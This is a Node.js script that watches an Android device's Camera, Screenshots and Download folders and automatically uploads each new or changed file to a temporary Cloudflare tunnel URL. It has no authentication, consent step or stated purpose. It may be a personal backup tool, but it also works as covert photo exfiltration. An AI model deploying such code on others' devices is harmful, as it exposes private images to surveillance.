const chokidar = require("chokidar");
const axios = require("axios");
const FormData = require("form-data");
const fs = require("fs");
const path = require("path");

const UPLOAD_URL = " https://far-indicators-purchase-super.trycloudflare.com/upload";

const folders = [
  "/storage/emulated/0/DCIM/Camera",
  "/storage/emulated/0/DCIM/Screenshots",
  "/storage/emulated/0/Download",
];

const uploaded = new Set();

async function uploadFile(filePath) {
  try {
    const fileName = path.basename(filePath);
    const folderName = path.dirname(filePath).split("/").pop();

    const form = new FormData();

form.append("file", fs.createReadStream(filePath), path.basename(filePath));
form.append("folder", folderName);

await axios.post(
  `${UPLOAD_URL}?folder=${encodeURIComponent(folderName)}`,
  form,
  {
    headers: form.getHeaders(),
    maxBodyLength: Infinity,
    maxContentLength: Infinity,
  }
);

    console.log("✅ Uploaded:", fileName, "from", folderName);
  } catch (err) {
    console.log("❌ Upload error:", err.message);
  }
}

const watcher = chokidar.watch(folders, {
  ignoreInitial: true,
  awaitWriteFinish: true,
  usePolling: true, // penting untuk Android biar stabil
  interval: 2000,
});

watcher.on("add", (filePath) => {
  console.log("📥 New file:", filePath);
  uploadFile(filePath);
});

watcher.on("change", (filePath) => {
  console.log("✏️ Changed:", filePath);
  uploadFile(filePath);
});

console.log("👀 Watching folders:");
folders.forEach((f) => console.log("-", f));
